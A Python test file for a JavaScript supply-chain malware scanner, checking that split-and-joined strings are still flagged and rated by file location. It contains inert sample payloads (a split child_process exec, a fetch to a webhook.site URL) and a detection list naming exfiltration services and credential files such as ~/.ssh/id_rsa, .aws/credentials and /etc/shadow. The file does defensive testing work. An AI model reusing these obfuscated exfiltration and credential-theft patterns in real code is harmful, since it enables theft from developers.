"""Fix loop F7 (review of #6: R6-8, R6-19, R6-22): `code.folded-indicator` past the extractor's
caps, in files that never run, and read in its source context. Inert snippets: parsed, never
run; hosts are reserved names or IANA special-purpose addresses."""

import time

import pytest

from kitsunox.core.models import PackageVersionRef, PublishInfo, Severity, VersionSnapshot
from kitsunox.lang.javascript import (
    EXCERPTS_UNREAD,
    INDICATOR_ANCHORS,
    MAX_FOLDED_CHARS,
    MAX_FOLDED_EXCERPTS,
    analyse_source,
)
from kitsunox.rules.folded import PATTERNS, FoldedIndicator, indicators
from kitsunox.stages.ast import CapabilityCache, CodeChange, code_change

CACHE = CapabilityCache(None)
SNAP = VersionSnapshot(
    ref=PackageVersionRef(ecosystem="npm", name="kx", version="1.0.0"),
    publish=PublishInfo(),
    manifest={},
)
IP = "192.0.0.9"  # global, but no server of anyone's (IANA's PCP anycast)
UUID = "0b5c3c1e-1111-4222-8333-444455556666"
PAYLOAD = (
    'require("child_" + "process").exec("id");\n'
    f'fetch(["https://webhook", "site/{UUID}"].join("."));\n'
)


def hits(source: str) -> set[str]:
    result = analyse_source(source.encode(), "javascript")
    return {what for f in result.folded_strings for what, _ in indicators(f)}


def change(tree: dict[str, bytes]) -> CodeChange:
    return code_change(SNAP, tree, None, CACHE, None, None)


# R6-8: the caps pick what is kept; they never hide an indicator.


def test_baseline_finds_both() -> None:
    assert hits(PAYLOAD) == {"child_process", "static.exfil-endpoint"}


def test_many_cheap_folds_before_the_payload() -> None:
    junk = "".join(f'x("k" + "{i}");\n' for i in range(300))
    assert hits(junk + PAYLOAD) == {"child_process", "static.exfil-endpoint"}


def test_large_folds_before_the_payload() -> None:
    junk = "".join(f'y("{"a" * 4096}" + "{i}");\n' for i in range(20))
    assert hits(junk + PAYLOAD) == {"child_process", "static.exfil-endpoint"}


def test_a_prefix_past_the_value_cut() -> None:
    pad = "A" * (MAX_FOLDED_CHARS + 4) + ";"
    source = (
        f'const P = "{pad}";\n'
        f'const m = (P + "child_" + "process").slice({len(pad)}); require(m);\n'
        f'const u = P + "https://disc" + "ord.com/api/webhooks/731946285017364829/x";\n'
    )
    assert {"child_process", "static.exfil-endpoint"} <= hits(source)


def test_an_excerpt_keeps_its_verbatim_spans() -> None:
    """A literal that holds the whole indicator, past the cut, is still no fold's doing."""
    pad = "A" * (MAX_FOLDED_CHARS + 4)
    source = f'const P = "{pad}"; const u = P + "x" + "see child_process docs";'
    assert hits(source) == set()


def test_too_many_anchored_excerpts_make_the_file_unread() -> None:
    junk = "".join(f'x("k" + "{i}");\n' for i in range(300))  # fill the kept strings first
    many = "".join(f'z("ngrok" + "{i}");\n' for i in range(MAX_FOLDED_EXCERPTS + 10))
    result = analyse_source((junk + many).encode(), "javascript")
    assert result.unread == EXCERPTS_UNREAD


def test_cap_reading_stays_fast() -> None:
    junk = "".join(f'x("k" + "{i}");\n' for i in range(20_000))
    started = time.perf_counter()
    analyse_source((junk + PAYLOAD).encode(), "javascript")
    assert time.perf_counter() - started < 20


@pytest.mark.parametrize(
    "text",
    [
        "discord.com/api/webhooks/123456789012345678/x",
        "discordapp.com/api/v10/webhooks/123456789012345678/x",
        "hooks.slack.com/services/T01234567/B01234567/x",
        "https://api.telegram.org/bot",
        "pastebin.com/abcd",
        "paste.ee/x",
        "hastebin.com",
        "webhook.site",
        "requestbin.net",
        "x.m.pipedream.net",
        "abc.oast.fun",
        "x.oastify.com",
        "burpcollaborator.net",
        "interact.sh",
        "a.ngrok.io",
        "a.ngrok-free.app",
        "a-b-c.trycloudflare.com",
        "x.serveo.net",
        f"http://{IP}:8080",
        f"tcp://{IP}",
        "~/.npmrc",
        "~/.ssh/id_rsa",
        '.ssh", "id_rsa',
        ".aws/credentials",
        ".git-credentials",
        ".bash_history",
        ".zsh_history",
        ".docker/config.json",
        ".kube/config",
        "Login Data",
        'Local State"',
        ".config/gcloud",
        "Exodus/exodus.wallet",
        ".electrum/wallets",
        "Library/Keychains",
        "/etc/shadow",
        "discord.com/api/webhooks/1",
    ],
)
def test_every_indicator_contains_an_anchor(text: str) -> None:
    """`INDICATOR_ANCHORS` must be a superset: each pattern's match holds an anchor word."""
    matched = [m for rule in PATTERNS for m in rule.pattern.finditer(text)]
    assert matched, text
    for match in matched:
        assert INDICATOR_ANCHORS.search(match.group(0)), match.group(0)


# R6-19: files that never run are LOW unless installing or loading the package reads them.


def test_a_test_fixture_is_low() -> None:
    tree = {"test/fixtures/obfuscated.js": b'require("child_" + "process")'}
    (finding,) = FoldedIndicator().evaluate_code(change(tree))
    assert (finding.severity, finding.weight) == (Severity.LOW, 1.0)


def test_the_same_in_lib_is_medium() -> None:
    tree = {"lib/x.js": b'require("child_" + "process")'}
    (finding,) = FoldedIndicator().evaluate_code(change(tree))
    assert finding.severity == Severity.MEDIUM


def test_a_running_place_wins_over_a_test_place() -> None:
    tree = {
        "a/test/x.js": b'require("child_" + "process")',
        "lib/y.js": b'require("child_" + "process")',
    }
    (finding,) = FoldedIndicator().evaluate_code(change(tree))
    assert finding.severity == Severity.MEDIUM
    assert finding.evidence[0].path == "lib/y.js"


# R6-22: the string is read as its plain twin would be, in place.


@pytest.mark.parametrize(
    "source",
    [
        f'const H = "{IP}"; const u = process.env.API_URL || "http://" + H + ":8080";',
        f'const H = "{IP}"; if (u === "http://" + H) {{ ok(); }}',
    ],
)
def test_context_lowerings_apply(source: str) -> None:
    assert "static.hardcoded-ip" not in hits(source)


def test_without_such_context_it_still_fires() -> None:
    assert "static.hardcoded-ip" in hits(f'const H = "{IP}"; fetch("http://" + H + ":8080/x");')
